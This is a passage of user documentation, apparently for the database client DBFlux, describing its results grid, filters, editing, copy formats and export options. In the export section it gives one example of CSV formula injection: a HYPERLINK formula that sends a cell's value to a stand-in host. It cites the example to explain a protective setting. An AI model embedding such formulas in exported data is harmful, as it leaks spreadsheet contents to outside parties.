# Working with Results

Results render in result tabs inside the document. Each table or collection
opens in the view its driver declares for that object, and offers the other
views it declares:

- **Table view** for relational tables and query results.
- **Tree view** for document collections (for example MongoDB, DynamoDB), with
  **Table** and **JSON** views of the same page (see
  [Document collections](DOCUMENTS.md)).
- **Table view** with a **Tree** view of the same rows for a table with JSON
  columns (see [JSON columns in a table](DOCUMENTS.md#json-columns-in-a-table)).
- **Chart above the grid** for a time series, such as an InfluxDB measurement or
  a TimescaleDB hypertable, when its rows can be charted (see
  [Time-series tables and collections](CHARTS.md#time-series-tables-and-collections)).
- **Key-value view** for Redis (see [Key-Value Browser](KEY_VALUE.md)).

A table with a vector column also lists the rows most
[similar](#similar-rows) to the one selected.

Event-stream-style containers open as event streams when the driver declares that
presentation.

## Results beside the editor

In a query tab the results sit below the editor. On a wide screen, move them to
the right of the editor with the panel button in the results header, the
**Show results on the right** entry of the pane actions, or **Move results
beside or below the editor** in the command palette. The same control moves
them back below. New query tabs open with the position you chose last.

Drag the divider to resize the two sides. The split you leave is remembered for
that position, one for results below the editor and one for results beside it:
new query tabs, showing the results again and the next start open with it. A
split that leaves one side under a fifteenth of the other is not restored, so a
divider dragged almost to an edge does not reopen the pane collapsed; that
split opens at half instead.

In either position, `Ctrl+j` moves the keyboard from the editor to the results
and `Ctrl+k` moves it back.

## Navigating the data grid

When the results panel has focus:

- `j`/`k` (or `Down`/`Up`) — move between rows.
- `h`/`l` (or `Left`/`Right`) — move between columns.
- `g`/`Shift+g` (or `Home`/`End`) — first / last row.
- `Ctrl+d`/`Ctrl+u` (or `PageDown`/`PageUp`) — page through rows.
- `[` / `]` — previous / next page of results (pagination).
- `f` focuses the toolbar; `/` focuses the search/filter.
- `z` toggles collapsing the panel.
- `m` (or `Shift+F10`) opens the row/cell context menu.
- `=` adds the selected cells' values to a table's `WHERE` filter (see
  [Filtering by a cell](#filtering-by-a-cell)).

The cell's context menu (`m`, `Shift+F10` or a right click) is grouped so it
fits on screen. On top are **Copy**, **Copy as ▸** (CSV, JSON, SQL IN list,
INSERT statements, Markdown table and, on a table, the row as a query),
**View value** and **Add to filter**. Then the editing entries: **Edit**,
**Edit in editor…**, **Paste** and **Set value ▸** (the column default, the
values the column's type offers, NULL, Expression… and the identifiers the
column can take, see [SQL expressions in cells](#sql-expressions-in-cells)). Then **Filter ▸**,
**Sort ▸**, **Column ▸** (hide, move, pin, fit width, Columns…) and **Row ▸**
(inspect, add, duplicate, the connection's own row actions, and Delete row on
its own at the end). Last come **More ▸** (Generate SQL ▸, Chart this query,
Find similar rows) and **Toolbar ▸**. Each part shows only what applies to the
cell, and each row keeps its shortcut. `Up` / `Down` move through the menu,
`Enter` or `Right` runs a row or opens its submenu, and `Left` or `Escape`
steps back out. A menu opened near the bottom or the right edge of the window
opens upwards or is shifted left, submenus open on the side with room, and a
menu taller than the window scrolls, keeping the highlighted row in view; the
column header menu and the export menu fit the window the same way.

In a table or result grid, `m` and `Shift+F10` open the menu on the selected
cell. For a cell scrolled out of view it opens at the grid's edge on that side,
off the header, the scrollbars and any pinned columns. The record view keeps it
inside the view, not on the selected field. In a document collection's tree the
menu opens at a fixed spot near the panel's top-left corner, not on the node.

With the mouse, a click selects a cell and `Shift`+click, or pressing and dragging, selects the range from it to another cell. A click on a row number selects the whole row, and `Shift`+click on another row number selects every row in between. `Ctrl`+click (`Cmd`+click on macOS) on a cell or a row number adds it to the selection, or takes it out when it is selected on its own; copying several ranges copies the rows and columns they cover, with cells outside the selection left empty. The extra ranges are for copying: delete, duplicate, save and the other row actions act on the row of the cursor, a right-click selects the cell under the pointer, and the record view treats `Ctrl`+click as a plain click. Dragging past an edge of the grid scrolls it that way, faster the further out the pointer is, and keeps extending the range until the button is released or the pointer comes back.

When the selection covers more than one cell, the status bar shows how many cells it holds and, for the numbers among them, their sum, average, minimum and maximum. NULLs and text are counted but left out of the figures, and the status bar says how many it skipped. The totals are worked out from the rows already loaded, unsaved edits included, without querying the database again.

## Record view

Press `i`, or use the Record toggle in the result status bar, to show
the active row as a Name / Value list that fills the result area. The header
names the row's position in the result. Fields are edited exactly like grid
cells, so unsaved changes, Save Row and revert work the same in both layouts;
`Up`/`Down` move between fields and `Left`/`Right` move between rows. Press
`i` again to return to the grid.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="images/results/record-view-dark.webp">
  <img src="images/results/record-view-light.webp" alt="The record view showing one customer row as a list of fields and values">
</picture>

## Column header menu

Right-click a column header for a menu scoped to that column: copy the column
name, order ascending or descending, clear the ordering, and every filter
operator, in one flat list. The table menu (`m`) also offers **Copy column
name** for the active cell's column, so the keyboard reaches it too. A left click on the header selects the whole column (`Shift`+click selects every column up to it, `Ctrl`+click, `Cmd`+click on macOS, adds or removes it); the arrow at the header's right edge cycles the sort, and shows a faint up/down arrow while the column is not sorted. With **Clicking a column header sorts the column** on (Settings > General > Data grid), a plain click on the header sorts it instead, as the arrow does.

To sort by several columns, `Shift`+click the arrow of another column: it becomes
the next sort key, ascending, and a further `Shift`+click turns it descending and
then takes it out of the sort. The arrow takes the click for itself, so
`Shift`+click on the arrow never extends the column selection the way
`Shift`+click on the rest of the header does. With more than one key, each sorted header shows
its place (1, 2, 3) next to the arrow, and rows that tie on the first key are
ordered by the second, and so on. A plain click on any arrow sorts by that
column alone again, in the direction it already had when it was a key. A table
whose primary key has several columns opens sorted by all of them, so its key
columns show 1 and 2 from the start. The column menu, and the cell menu's
**Sort ▸**, offer the same as **Add to sort: column ASC** and **Add to sort:
column DESC**, which also change the direction of a
column that is already a key, and **Remove ordering** drops every key. A table
sends all keys to the database as one `ORDER BY`; a query result is sorted in
memory. On a table still in its default order (its primary key), the first
added key replaces that order, since rows sorted by the primary key first have
no ties left for another column to order; removing the ordering returns to the
default order.

`Shift+m` opens the same menu from the keyboard, for the column of the selected
cell. The menu ends with a **Column** section of view settings, which change
how the grid shows the column and never the query. **Fit width** sizes the
column to its header and its loaded values, up to 640 pixels so one long JSON
value does not push the rest of the grid off screen; a double-click on the
resize edge at the header's right border does the same.

**Hide column** takes the column off the screen, and **Columns…** lists every
column with a check mark on the shown ones: `Enter`, `Space` or a click shows
or hides the highlighted column while the list stays open, **Show all
columns** brings every hidden one back, and `Escape` closes it. **Move left**
and **Move right** move the column one place; dragging a header onto another
header moves its column into that place.

**Pin column** keeps the column at the left edge, right after the row numbers,
while the grid scrolls sideways, like a frozen pane: pin `id` and `created_at`
to keep them in view on a wide log table. Pinned columns lead the grid in the
order they were pinned and show a pin in their header; **Unpin column** lets
the column scroll again, as the first of the others. Selecting, editing,
sorting, resizing and the row numbers work the same on pinned columns. Move
left and Move right stay on their side of the pinned edge; dragging a header
across it pins or unpins its column. Pinned columns take at most two thirds of
the grid's width, so the other columns always keep room: in a narrow grid the
pinned columns past that scroll with the others until it is wide enough again.

The query keeps reading every column (a table still runs `SELECT *`); to leave
a column out of the query itself, use the query builder's projection. Copy,
Copy as CSV and Copy as JSON follow the screen: the shown columns, in the order
the grid shows them. Copy row, Copy as Query and Export use the whole row in
the result's own order, hidden columns included. A table remembers its layout
for its connection, database, schema and table, across closing it and
restarting DBFlux; moving every column back to the table's own order with all
of them shown forgets it. A query result keeps its layout while its tab is
open. A document grid keeps the order of its fields and offers only Fit width.

## Value panel

Right-click a cell and choose **View Value**, or press `v`, to open the cell
in the inspector rail on the right. The panel shows the value as JSON, XML or
plain text — detected from the content, and only when it really parses — with
pretty-print, compact and word wrap. You can edit there: **Save** commits the
row directly, **Revert** discards the edit. The panel follows the selected cell
as you move through the grid, except while it holds an unsaved change.

A binary cell (`bytea`, `BLOB`, `varbinary` and the like) opens as a hex dump,
read-only. When its bytes are a PNG, JPEG, GIF, WebP or BMP image, recognized
from the bytes themselves and not from the column name, the panel shows the
picture instead, scaled down to fit, with its pixel size, format and byte size
under it. **Hex** switches to the hex dump and **Image** back. **Save image
as…** writes the stored bytes to a file and **Copy image** puts the image on the
clipboard; both are also Toolbar entries of the grid's context menu (`m`). A text
cell holding an image as base64, bare or as a `data:image/...;base64,` URI,
opens on the picture the same way, with **Text** to switch back to the text.

Images above 32 MB or 32 megapixels are not decoded, and neither is a value that
ends before its image does, as one cut short by a size limit would: the panel
says why above the hex dump. Animated images show their first frame, and SVG is
not drawn. The hex dump of a large value stops after its first 64 KB.

## Row inspector

Press `Ctrl+Space`, or right-click a row and choose **Inspect Row**, to open
the selected row in the inspector rail on the right. It lists every column of
the row with its value and marks primary and foreign key columns. The inspector
follows the selected row as you move through the grid; the pin button in its
header keeps it on the current row instead. **Edit**, **Duplicate** and
**Delete** at its foot act on the inspected row when the result is editable.
Press `Ctrl+Space` again, or the close button, to dismiss it.

Under **References** the inspector lists the row's foreign keys in both
directions:

- **Outgoing** — a single-column foreign key of this row points at another
  table. The entry names that table and the row it points at, by its readable
  label once resolved ("María López · #8"), or by its key until then. Click it
  to open the referenced table on that row: DBFlux reuses the table's existing
  tab — opening one if none is open — and replaces its filter with a
  primary-key equality, so the referenced row is the one in view.
- **Incoming** — other tables hold foreign keys that point at this row. Each
  entry names the table and counts how many of its rows reference this one;
  counts load in the background. These entries are informational only.

Foreign-key cells in the grid can show the same referenced-row label next to
the id: turn on **Show referenced-row labels in foreign-key cells** in
[Settings](SETTINGS.md). The row inspector resolves references regardless of
that setting.

## Filtering results

The data grid toolbar has a `WHERE` filter input that re-runs the query with the
condition you type. For SQL connections it supports two styles:

- **Raw `WHERE`** — type a plain condition (for example `status = 'active'`). This
  is the default behavior.
- **Relational (ORM-style) paths** — type a dotted path that walks foreign keys,
  for example `created_by.email LIKE '%@acme.com'` or
  `created_by.organization.name = 'Acme'`. DBFlux resolves the path against the
  table's foreign-key metadata and joins through to the referenced table for you;
  there is no need to write the JOINs by hand.

When a relational filter resolves, a chip shows how many joins it added. If a
segment is ambiguous or cannot be resolved, an inline error appears with an
**Open in builder** link that opens the visual query builder seeded with the
joins resolved so far. Non-dotted input always keeps the raw-`WHERE` behavior.

The filter input also offers schema-aware autocomplete (same navigation as the
builder — see [Schema-aware autocomplete](QUERY_BUILDER.md#schema-aware-autocomplete)).

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="images/results/filtering-dark.webp">
  <img src="images/results/filtering-light.webp" alt="The customers table filtered by a WHERE condition typed in the filter bar">
</picture>

### Filtering by a cell

The **Filter** submenu of a cell's context menu (`m`, or a right click) narrows
the filter to the cell's value with `=`, `<>`, `<`, `>`, `LIKE`, `IS NULL` and
the other operators the column's type allows, and its last entry clears the
filter. A middle-click on a cell does the same with `=` in one step (`IS NULL`
for a NULL cell) and selects the cell; `Shift` with the middle-click excludes
the value instead (`<>`, or `IS NOT NULL` for a NULL cell).

`=`, or **Add to filter** at the top of the cell menu, adds the selected cells:
one condition per selected column, the column's values as `column = value`, or
as `column IN (...)` when several cells of it are selected, each value once.
Every way keeps the current filter as an `AND` term, in parentheses when it has
a top-level `OR`, so `status = 500` becomes `status = 500 AND "method" =
'getbets'`, and a condition the filter already holds is not added twice.
Binary, JSON and nested values cannot be added this way.

### Undoing a filter

Every new `WHERE` filter a table is read with is a step of the grid's Undo and
Redo, whichever way it was applied (`Enter`, a history entry, a middle-click
or `=`, the Filter submenu, clearing the filter). With the grid focused, Undo first takes
back the cell edits made since the table was last read, newest first, and then
puts the previous filter back and reads the table with it from the first page;
Redo goes forward the same way. While the `WHERE` field has the keyboard, Undo
and Redo edit its text as before. A filter step never drops pending edits: with
edits that Undo cannot take back, it is refused with the same message a reload
shows. It also works in a read-only grid, where there are no edits to undo.
Sort order and `LIMIT` changes are not undo steps.

### Filter history

Every filter a table was read with successfully is kept for that table
(connection, database, schema and table), newest first, up to 50 per table,
and survives a restart. Applying a filter again moves it to the top instead of
listing it twice, and a filter the database rejected is not kept. Only the
filter text is stored, never rows.

Open the list with the history icon at the left of the `WHERE` field, with
**Filter history** in the Toolbar entry of the table menu (`m`), with `Ctrl+r`
(`Cmd+r` on macOS) in the field, or with `Up` / `Down` in the field while it is
empty or the caret is at its start. The list opens with the keyboard in its
search field, which starts empty. Typing there narrows the list to the filters
that contain every word typed, in any order and ignoring case: `status 500`
finds `status = 500 AND method = 'x'`. The matched words are highlighted in the
rows, and the newest match is highlighted for `Enter`. `Up` / `Down` move the
highlight, `Ctrl+r` again moves to the next older match, and `Enter` applies the
highlighted filter. `Shift+Delete` or the × of a row removes that filter, and
the last row, **Clear history**, forgets every filter of the table. `Escape`
clears the search first; a second `Escape` closes the list and returns to the
`WHERE` field.

The query history of a document collection (the history button of its query bar)
is kept across restarts the same way.

### Quotes after a comparison

With **Insert quotes after a comparison in the WHERE filter** on (Settings →
General → Data grid, off by default), typing a comparison after a text or
date/time column of a SQL table inserts the quotes for its value: `method =`
becomes `method = '|'` with the caret between them. A space or quote typed right
after, out of habit, is absorbed; once you typed the value, a `'` typed in front
of the closing quote steps over it instead of adding one; and `Backspace` right
after the insertion removes the quotes again. Numbers, booleans, `IS NULL`,
`IN (...)`, text inside a string literal and pasted text get no quotes. See
[Settings](SETTINGS.md#data-grid) for the operators.

## Similar rows

On a table with a vector column (today a PostgreSQL table with a pgvector
`vector` column), press `Shift+s` or choose **Find similar rows** in the row
menu to list the rows nearest to the selected row. The menu entry names the
column it reads and how many rows it lists, or why it cannot run: the row has no
value in that column, or the grid holds unsaved changes, which must be saved or
reverted first.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="images/results/similar-rows-dark.webp">
  <img src="images/results/similar-rows-light.webp" alt="The products table after Find similar rows: the selected row pinned on top as the anchor, its ten nearest rows ordered by L2 distance, and the bar with the vector column, the distance and K">
</picture>

The grid then shows the selected row pinned on top, marked `anchor`, and its 10
nearest rows below it, closest first. The first column holds the distance, under
a header that names it. A bar replaces the filter row:

- The column picker chooses the vector column. With the cursor on a vector
  column, the search starts on that column; otherwise on the table's first one.
- **L2**, **Cosine** and **Inner product** switch the distance. Inner product
  shows the product itself, highest first.
- **K** sets how many rows to list, from 1 to 1000.
- **Back to table**, or `Esc`, returns to the table page with its filter.

The selected row is left out of its neighbors by its primary key, rows without a
vector are not listed, and similar rows are read-only. A distance that is not a
number shows a dash. `halfvec` and `sparsevec` columns do not offer the search.

## Editing and CRUD

In the data grid:

- `o` — add a row.
- `x` — delete the selected row.
- `Delete` — mark every row that holds a selected cell for deletion.
- `r` — rename / edit (context-dependent).
- `y` — copy the selected row.
- `Ctrl+c` (`Cmd+c`) — copy the selected cell(s) to the clipboard.

The edit bar of an editable table starts with **+** and **−**, as in a
database IDE: **+** adds a row below the active one, as `o` does, and **−**
marks every row that holds a selected cell for deletion, as `Delete` does; Save
deletes them, after the usual confirmation. **−** is disabled while no cell is
selected, **+** on a table that takes no new rows, and both on similar rows;
their tooltips give the shortcut, or the reason they are disabled.

With several cells selected, `Enter`, `F2` or a double-click on one of them opens the editor for all of them, and the status bar says how many cells the edit will change. The value you commit is written to every selected cell of the same column type that can take it, as unsaved changes that Save and Revert handle like any other edit, and one undo (`u` or `Ctrl+z`) takes the whole edit back. Cells in read-only columns, rows marked for deletion and values the inline editor does not edit (JSON, long or multi-line text) are skipped, and so are key columns when the selection spans several rows, since one value in every row's key could never be saved; a value picked from a column's list of allowed values goes only to columns with the same list.
A value longer than 100 characters, or one with a line break, is edited in the cell editor dialog. The dialog highlights JSON and XML values; a value with a line longer than 4096 bytes, such as HTML with an embedded base64 image, opens as plain text without wrapping, so it opens quickly and scrolls sideways.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="images/results/editing-dark.webp">
  <img src="images/results/editing-light.webp" alt="The customers table with one edited cell not yet saved, and the Save and Revert buttons enabled">
</picture>

### Editing long values

JSON columns and long values open in the modal cell editor. A text cell whose
content parses as a JSON object or array, or as XML, opens there in the same
editor a JSON column gets, detected the same way the value panel detects it:
pretty-printed, with syntax highlighting, line numbers and folding, a status
line that says whether the text still parses, and **Format** and **Compact**.
The title names both the column type and the format, for example
`Edit raw_result (TEXT · JSON)`. Bare numbers and strings stay plain text.

Showing a value pretty does not change how it is stored. A value stored on one
line is saved compact again, with only the whitespace between tokens removed,
so key order, numbers such as `2312.64496440` and strings such as
`"2725.8328350479"` stay exactly as written. A value stored over several lines
is saved as edited, and **Save** without a change creates no pending edit. If
the text of a text column no longer parses, the first **Save** shows a warning
and the second saves it as typed; a JSON column refuses it.

**Copy** puts the editor's text on the clipboard as shown, unsaved edits
included, and **Copy compact** copies it compacted. Drag the editor's right or
bottom edge or its bottom-right corner to resize it, or maximize it with the
button next to the close button or a double click on its title bar. The editor
stays inside the panel it opens over, so its title bar and its buttons remain
in view at every size, however long the value. The size is remembered for the
next value; **Reset size**, the button before the maximize button, gives the
editor its default size back and forgets the remembered one.

| Keys | Action |
|------|--------|
| `Ctrl+s` (`Cmd+s`) | Save |
| `Ctrl+Shift+k` / `Ctrl+Shift+h` | Copy / Copy compact (`Cmd` on macOS) |
| `Ctrl+Shift+u` / `Ctrl+Shift+j` | Format / Compact |
| `Ctrl+Shift+Enter` | Maximize or restore the editor |
| `Ctrl+Shift+Backspace` | Reset the editor to its default size |

`Ctrl+c` (`Cmd+c`) keeps copying the selected text.

### Review changes before saving

**Review** in the edit bar, next to Save and Revert, or `Ctrl+Alt+S` (`Cmd+Alt+S` on macOS), shows the statements Save will run for the table's unsaved changes, in the order it runs them: deletes, then new rows, then edited rows. They are built by the save itself and rendered by the connection's driver, so they are what the database receives, with SQL expressions unquoted. Values are written into the statements as literals; the MySQL, MariaDB, PostgreSQL, SQLite and SQL Server drivers send no bind parameters. A change that cannot be saved (a row without its key) shows as a comment saying why.

From the review, **Save** (or `Enter`) runs those statements, without the separate confirmation deletes otherwise ask for; **Copy SQL** copies them as a script; **Cancel** (or `Escape`) closes the review and keeps the changes. With **Review changes before saving** on in Settings > General > Data grid, every Save of a table grid opens the review first.

### Generated IDs

A cell can be given a new identifier generated by DBFlux and written as an ordinary value, so it works with every database: **UUID v4** (random), **UUID v7** (time-ordered), **KSUID** (27 characters, sortable by second) and **ULID** (26 characters, sortable by millisecond).

- The cell menu's **Set value** submenu has an entry for each kind the column can store. On a cell of a larger selection, every selected cell gets its own new value, never a copy, and one undo takes them all back.
- For a column that looks like an identifier (a `uuid` type, a key, a text column sized for one of the kinds, or a name such as `user_id`), the list under the inline editor offers the kinds first, UUIDs on top; `Down` / `Up` write a new value into the editor. Committing it over a multi-cell selection again gives each cell its own value.
- The cell editor dialog shows a **Generate …** button per kind.

A `uuid` or `uniqueidentifier` column takes the UUIDs in their hyphenated form. A text column takes the kinds that fit its declared length: a `char(36)` the UUIDs, a `char(27)` a KSUID, a `varchar(30)` a KSUID or a ULID, and a column of unknown length all four. Binary columns such as MySQL's `binary(16)` are not offered generated IDs, because the grid writes text and they need the raw 16 bytes; set the cell to the `UNHEX(REPLACE(UUID(), '-', ''))` expression there instead (see [SQL expressions in cells](#sql-expressions-in-cells)).

### When results are editable

Plain table browses are editable when the table has a primary key. Results
produced by the **visual query builder** (SELECT mode) are also editable, but
only when they are provably bound to a single table: the result maps 1:1 to one
underlying table and every primary-key column of that table is projected under
its original name. Edits and deletes then build their `WHERE` from the projected
primary-key values.

JOINs are allowed: columns from the source table are editable, while joined
columns are read-only.

A builder result falls back to **read-only** — with a toolbar hint explaining why
— when any of these hold:

- The query aggregates or uses `GROUP BY` / `HAVING`.
- The projection is a wildcard across a JOIN.
- A primary-key column is missing or projected under an alias.
- The table's keys have not been loaded from the schema cache yet (the grid
  upgrades itself to editable once the keys arrive).

Free-form SQL typed into the editor stays read-only; inline edit applies only to
plain table browses and builder-generated SELECTs.

### SQL expressions in cells

A cell normally holds a literal: what you type is saved as a quoted value, so
typing `now()` stores the text `now()`. To save a SQL expression the database
evaluates (`now()`, `gen_random_uuid()`), mark the cell as an expression
explicitly. Text is never detected as an expression.

- **Set value** in the cell menu opens a submenu with **Column default**
  (disabled, with the reason, when the column has no default), the values the
  connection's dialect offers for the column's type, **NULL**, and
  **Expression…**.
- In the inline editor, `Ctrl+Shift+I` flips between literal and expression
  mode, and opens the editor in expression mode when none is open. In
  expression mode the editor shows an `ƒx` marker and lists the type's values
  under the cell; `Up` / `Down` put one in the input and `Enter` saves it.
- **Set to default** (`Ctrl+Shift+0`) stages the column's default expression.

An expression cell is drawn with `ƒx` in the accent color, and copying it
copies the expression text. A save that writes an expression asks for
confirmation first, because the expression is placed in the statement as
written instead of being bound as a value. Declining does not save that
expression and keeps its edits staged. In a batch save the rows before it are
already written, and the rows after it are not. Only SQL tables offer
expressions; document grids do not.

### Aggregated results

When a result comes from a grouped (`GROUP BY`) query, rows show the aggregated
output and editing is disabled — add-row, delete-row, edit-cell, and inspect-row
are unavailable, with explanatory tooltips. Pagination counts the grouped rows
(not the underlying rows), so the page total is accurate. Aggregate columns keep
the correct column kind, so charting still works.

## Copy as CSV or JSON

The **Copy as ▸** submenu of a table result's context menu, below **Copy**,
starts with **CSV** and **JSON**. They copy the selection, whether one range or several picked
with `Ctrl`+click, through the same exporter as **Copy loaded rows to
clipboard**: CSV starts with a header row of the column names, and JSON is an
array with one object per row, keyed by column name, with numbers, booleans and
`null` kept as such. Every row and column the selection covers is included; a
cell inside that area but outside the selection is empty in CSV and `null` in
JSON. The copies follow what the grid shows: an unsaved edit is copied with
its new value and an added row that is not saved yet at its place. In JSON,
columns that share a name (`a.id` and `b.id` of a join) share one key, which
takes the value of the last of them. Plain **Copy** (`Ctrl+c`) copies
tab-separated text, also with unsaved edits and added rows, without a header
unless **Include column names when copying** is on in Settings → General →
Data grid, which starts it with a line of the copied columns' names.
`Ctrl+Alt+c` (`Cmd+Alt+c` on macOS) runs **Copy as JSON** from the keyboard;
the menu shows it next to the item.

Below them the submenu has three more extractors:

- **Copy as SQL IN list** copies the selected values of one column as a list
  for a `WHERE ... IN`, such as `('a', 'O''Brien')` or `(1, 2, 3)`, quoted the
  way the connection's driver writes literals (ANSI quoting for a result
  without a connection). A value selected more than once is listed once and
  `NULL` is left out, since `IN (NULL)` matches nothing; a selection of NULLs
  alone copies nothing and says so. With several columns selected it lists the
  leftmost one. A collection's menu does not offer it.
- **Copy as INSERT statements**, on a table, copies one `INSERT` per selected
  row with the selected columns, written by the same driver generator as
  **Copy as Query**. Each row gives its own values for those columns, even
  where a cell inside the selected area is not itself selected, and a row
  holding a value the driver cannot write is left out. It is not offered on
  grouped rows or on a query builder join, whose columns are not all the
  table's.
- **Copy as Markdown table** copies the same rows and columns as Copy as CSV as
  a Markdown table with a header row; `NULL` and unselected cells are empty,
  bytes are written as `\x` hex and arrays and documents as JSON, and `|`,
  `&`, `<` and line breaks inside values are escaped.

All three copy what the grid shows, as Copy as CSV does: an unsaved edit with
its new value and a row added in the grid and not saved yet at its place.

The table cell context menu (right click, or `m`) also lists **Copy as Markdown**
right after **Copy**. It copies the selected range as a Markdown table, or every
loaded row when one cell is selected, exactly like **Markdown** in the export
menu's copy section. The command palette lists the same action as **Copy as
Markdown** (`results_copy_as_markdown`); it has no default key binding, and
Settings → Keybindings lists it under Results with **No shortcut**, ready to
take one. Right-clicking a cell inside
the current selection keeps that selection, so these copy entries act on the
whole range; right-clicking outside it selects the clicked cell.

## Copy as Query

The **Copy as ▸** submenu ends with the row as a query (INSERT, UPDATE or
DELETE, under a caption naming the connection's language), which generates a
driver-specific mutation statement (or envelope, for non-SQL drivers) from the
selected row using the driver's own query generator. The document view's menu
keeps it as a submenu of its own.

## Exporting

Press `Ctrl+e` (`Cmd+e`) in the results panel, or run **Export results** from the
command palette. The available formats depend on the result shape and include:

- **CSV**
- **JSON (pretty)** and **JSON (compact)**
- **Markdown** (a GitHub Flavored Markdown table, for table results; integer and float columns are right-aligned)
- **Text**
- **Binary** (for binary-shaped results)

The top of the menu chooses what is exported, and the **Save as file** and
**Copy to clipboard** formats below it follow that choice:

- **Rows**: **Selected** writes the rows that hold a selected cell as the grid
  shows them, unsaved edits and added rows included, as Copy as CSV does;
  **Loaded** the rows the grid holds (for a table, the current page), and
  **All** every row of the table or collection (see below; offered only where
  the grid can read it again page by page). **Selected** is disabled, with the
  reason under the row, until a cell is selected.
- **Columns**: **Visible**, the default, writes the shown columns in the order
  the grid shows them, so hidden columns are left out and moved or pinned
  columns keep their place. **All** writes every column in result order, hidden
  ones included. **Selected** writes the shown columns that hold a selected
  cell, in screen order. Selected rows with selected columns write the cells of
  a selected range with their values; with several `Ctrl`+click ranges, every
  row and column they cover.
- **Include header row (column names)**, on by default, and **Delimiter**
  (comma, semicolon or tab) apply to CSV saved or copied from this menu and to
  Export all rows as CSV. The context menu's Copy as CSV is not affected.
- **Protect against spreadsheet formulas**, off by default, puts a `'` before
  every text cell and column name that starts with `=`, `+`, `-`, `@`, a tab or
  a carriage return in CSV saved or copied from this menu and in Export all
  rows as CSV. A spreadsheet runs such a cell as a formula when it opens the
  file, and data from a server can carry one on purpose, for example
  `=HYPERLINK("https://example.com/?"&A1)`. With the option on, the spreadsheet
  shows the text instead; numbers are not changed. Leave it off when the file
  is read by another program, which then sees the `'`. Multi-table export
  folders (Export Data) never change their values. For Copy and Copy as CSV,
  use the setting **Protect copied cells against spreadsheet formulas** in
  Settings > General > Data grid.

The caption over the options states what the formats write, for example
"Export 12 selected rows, 4 columns", and the toast after a save or copy states
the same rows and columns with the path or the byte count. The menu opens on the
first format, so `Ctrl+e` `Enter` still saves at once. `k` or `Up` moves up to
the options; `Enter`, `Right` or `l` on an option row steps to its next choice,
passing over the ones that do not apply, or ticks the header checkbox, and a
click picks a choice directly. Your choices are kept for every grid, not per
table, and across restarts.

With **Rows** set to **All**, the menu offers **Export all rows to file**, in
CSV, JSON (one array with an object per line) or JSON Lines (one object per
line, `.jsonl`), or as an HTML table, a Markdown table or XML for reading and
sharing. It reads the whole table or collection
again with the grid's current filter, sort and column selection, one page at a
time, writes the columns the **Columns** option picks, and streams it into the
one file you choose, so the data never has to fit in memory. A table shown through the query
builder or a relational filter is read through the same query, starting at its
offset and stopping at its limit when it sets one. The export runs as a task in
the Tasks panel, which shows its progress and can cancel it; the toast states
the total row count and the path.

HTML, Markdown and XML files are for reading, not for import: importing a folder
that holds one of them stops at that table, which fails with a message that its
format cannot be imported, and the tables after it are not attempted. XML writes a `<row>` per row and a `<field name="...">` per column,
with `null="true"` for a NULL so it stays distinct from an empty value.

The export wizard (**Export Table…** in the sidebar) writes each selected table
to its own file in a new folder, next to a `manifest.json`. Its Format step
offers the options a format uses and hides the others:

- **Delimiter** (CSV only): comma, semicolon, tab or pipe.
- **Encoding** (CSV only): UTF-8, UTF-8 with BOM, UTF-16LE (with BOM) or
  Windows-1252. A character Windows-1252 cannot represent stops the export with
  an error naming it, instead of being replaced.
- **NULL text** (CSV, HTML and Markdown): the text written for NULL, empty by
  default. JSON and JSON Lines always write `null`, and XML marks a NULL with
  `null="true"`. A value whose text equals a non-empty NULL text would be read
  back as NULL, so the export stops with an error naming the value and the
  column; choose another NULL text. With the default empty NULL text, an empty
  string and NULL are written the same way, so a CSV import reads both back as
  NULL; set a non-empty NULL text such as `\N` to keep empty strings.
- **Dates** (every format except SQL): RFC 3339 (the default), `YYYY-MM-DD HH:MM:SS` in
  UTC, or epoch seconds, which JSON and JSON Lines write as a number. A date is
  written as `YYYY-MM-DD` under the first two and as its midnight (UTC) under
  epoch, and a time as `HH:MM:SS` under `YYYY-MM-DD HH:MM:SS` and as seconds
  since midnight under epoch.
- **Rows per INSERT** (SQL only): how many rows go into each `INSERT`
  statement, 500 by default and at least 1. A driver that limits rows per
  statement, such as SQL Server with 1000, caps the value.

SQL is offered in the export wizard only when the source connection's driver
can generate bulk `INSERT` statements. It writes one `<schema>.<table>.sql` file
per table of `INSERT` statements in that connection's own dialect: each
statement holds one batch of rows, names the table the way the dialect writes
it and ends with `;`. The script replays into an empty copy of the table;
running it twice fails on unique keys or duplicates the rows. A PostgreSQL
`GENERATED ALWAYS AS IDENTITY` column is written with `OVERRIDING SYSTEM VALUE`,
and a SQL Server table with an `IDENTITY` column is wrapped in
`SET IDENTITY_INSERT ... ON;` and `OFF;`, so the original ids are kept. After a
PostgreSQL table's last statement the script moves the sequence of every
identity or serial column past the exported values (`setval`): to the largest
for an ascending sequence and to the smallest for a descending one, so a default
insert after the replay does not reuse an id; SQL Server advances an identity
seed by itself when explicit values are inserted. Columns the database computes (PostgreSQL
and MySQL/MariaDB generated columns, SQL Server computed, `rowversion` and temporal
period `GENERATED ALWAYS AS ROW START/END` columns) are left out of
the statements so the database computes them again on replay. A table
with no rows writes an empty file. The dialect
decides how NULL and dates are written, so the NULL text, delimiter, encoding
and date options do not apply and are hidden. SQL files are not importable yet:
importing a folder that holds one fails that table with the message that the
format cannot be imported. **Export all rows to file** does not offer SQL.

When the source connection cannot write SQL, the Format step does not list it
and says why under the format picker: its driver can't generate `INSERT`
statements, so export as CSV or JSON instead. Every state that switches
**Continue** off says why. The footer names what to fix (**Rows per INSERT**,
**Chunk size**, the folder, or an empty table selection), and an invalid field
shows a danger frame, an alert icon and a hint. When the run ends, the dialog
lists one row per table with its outcome. A table the run never reached after a
failure says so, and a failed run says what to do next: files already written
stay in the folder, a failed run writes no `manifest.json`, so the folder cannot
be imported as a whole, and each completed CSV or JSON file can still be
imported with **Choose File…**.

Each file is named `<schema>.<table>.<extension>`. Path separators, `:` and
control characters in a schema or table name become `_`, a Windows device name
such as `CON` gets a `_` prefix, and two tables that would share a file name are
numbered `-2`, `-3`, ...; the manifest records the name each file got. Importing
a folder accepts only plain file names in the manifest: an entry with a path, a
drive letter or a Windows device name is refused.

The defaults write exactly what earlier versions wrote. The manifest records
the options that shaped a file, so importing the folder reads it back the same
way; a manifest without them means the defaults. **Export all rows to file**
always uses the defaults.

A document collection exported as JSON or JSON Lines writes each document
whole, one object per line, with every field it has. As CSV, HTML, Markdown or
